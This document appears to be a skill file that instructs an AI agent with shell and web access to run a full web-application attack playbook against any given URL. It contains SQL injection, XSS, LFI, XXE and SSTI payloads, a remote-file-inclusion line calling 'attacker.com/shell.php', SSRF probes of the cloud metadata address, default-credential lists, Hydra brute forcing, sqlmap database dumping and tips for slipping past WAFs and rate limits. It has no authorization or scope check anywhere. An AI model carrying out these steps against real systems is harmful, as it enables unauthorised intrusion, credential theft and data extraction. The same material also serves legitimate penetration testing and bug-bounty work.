---
name: bb-web
description: |
  Comprehensive web application testing for HTTP/HTTPS services.
  Includes directory fuzzing, vulnerability scanning, technology fingerprinting, and common exploit checks.
  Use this when a web service is discovered.
argument-hint: "<target-url> [--depth <1-3>] [--wordlist <path>]"
allowed-tools:
  - Bash
  - Read
  - Write
  - WebFetch
  - Glob
  - Grep
  - TodoWrite
---

# Web Application Testing

## Overview
Comprehensive web application security testing including reconnaissance, vulnerability identification, and exploitation guidance.

## Phase 1: Technology Fingerprinting

### Identify Stack
```bash
# Whatweb for technology detection
whatweb -a 3 <URL>

# Wappalyzer-style detection
curl -sI <URL> | grep -i "server\|x-powered-by\|x-aspnet"

# Check for common CMS
curl -s <URL>/wp-login.php | head -5  # WordPress
curl -s <URL>/administrator/ | head -5  # Joomla
curl -s <URL>/admin/ | head -5  # Generic admin
curl -s <URL>/user/login | head -5  # Drupal
```

### Check Headers
```bash
# Security headers analysis
curl -sI <URL> | grep -iE "x-frame|x-xss|x-content-type|content-security|strict-transport"
```

## Phase 2: Directory Discovery

### Standard Fuzzing
```bash
# Gobuster with extensions
gobuster dir -u <URL> -w /usr/share/wordlists/dirb/common.txt \
    -x php,html,txt,bak,zip,tar.gz,config,xml,json \
    -o web/gobuster.txt

# Feroxbuster recursive
feroxbuster -u <URL> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
    -x php,html,txt,bak -d 2 -o web/ferox.txt
```

### API Discovery
```bash
# API endpoints
gobuster dir -u <URL>/api -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt

# Swagger/OpenAPI
curl -s <URL>/swagger.json
curl -s <URL>/api-docs
curl -s <URL>/openapi.json
```

### Backup Files
```bash
# Common backup patterns
for ext in bak old orig backup ~; do
    curl -s -o /dev/null -w "%{http_code} - <URL>/index.php.$ext\n" <URL>/index.php.$ext
done
```

## Phase 3: Vulnerability Scanning

### Nikto
```bash
nikto -h <URL> -o web/nikto.txt
```

### Nuclei (if installed)
```bash
nuclei -u <URL> -t cves/ -o web/nuclei.txt
```

### Manual Checks
```bash
# SQL Injection test points
curl "<URL>/page?id=1'"
curl "<URL>/page?id=1 AND 1=1"
curl "<URL>/page?id=1 AND 1=2"

# XSS test
curl "<URL>/search?q=<script>alert(1)</script>"

# LFI test
curl "<URL>/page?file=../../../etc/passwd"
curl "<URL>/page?file=....//....//....//etc/passwd"

# RFI test
curl "<URL>/page?file=http://attacker.com/shell.php"
```

## Phase 4: Authentication Testing

### Default Credentials
Common pairs to try:
- admin:admin
- admin:password
- admin:admin123
- root:root
- administrator:administrator
- test:test
- guest:guest

### Brute Force
```bash
# Hydra for login forms
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt \
    <TARGET> http-post-form "/login:username=^USER^&password=^PASS^:Invalid"
```

### Session Testing
```bash
# Check for session cookies
curl -c cookies.txt -b cookies.txt <URL>/login -d "user=test&pass=test"

# Check session randomness
for i in {1..5}; do
    curl -sI <URL>/login | grep -i "set-cookie"
done
```

## Phase 5: Common Vulnerabilities

### File Upload
1. Find upload functionality
2. Test allowed extensions: .php, .phtml, .php5, .phar
3. Try double extensions: .php.jpg, .jpg.php
4. Content-type bypass
5. Magic bytes manipulation

### SQL Injection
```bash
# Automated with sqlmap
sqlmap -u "<URL>/page?id=1" --batch --dbs

# With POST data
sqlmap -u "<URL>/login" --data="user=admin&pass=test" --batch
```

### Command Injection
Test payloads:
- `; id`
- `| id`
- `$(id)`
- `` `id` ``
- `%0aid`

### SSTI (Server-Side Template Injection)
Test payloads:
- `{{7*7}}` → 49
- `${7*7}` → 49
- `<%= 7*7 %>` → 49
- `#{7*7}` → 49

### XXE (XML External Entity)
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

### SSRF (Server-Side Request Forgery)
Test payloads:
- `http://127.0.0.1`
- `http://localhost`
- `http://169.254.169.254` (AWS metadata)
- `file:///etc/passwd`

## Phase 6: CMS-Specific Testing

### WordPress
```bash
wpscan --url <URL> -e vp,vt,u
```

### Joomla
```bash
joomscan -u <URL>
```

### Drupal
```bash
droopescan scan drupal -u <URL>
```

## Output Format

```markdown
# Web Testing Results: <URL>

## Technology Stack
| Component | Value |
|-----------|-------|
| Server | |
| Framework | |
| CMS | |
| Language | |

## Directories Found
| Path | Status | Size | Notes |
|------|--------|------|-------|

## Vulnerabilities Identified
### Critical
- [CVE or description]

### High
- [Issues]

### Medium
- [Issues]

## Exploitation Paths
1. [Most promising vector]
2. [Alternative]

## Credentials Found
| Username | Password | Source |
|----------|----------|--------|
```

## Error Handling
- If blocked by WAF, try slower scanning
- If 403 on fuzzing, try different user-agent
- If rate limited, add delay between requests
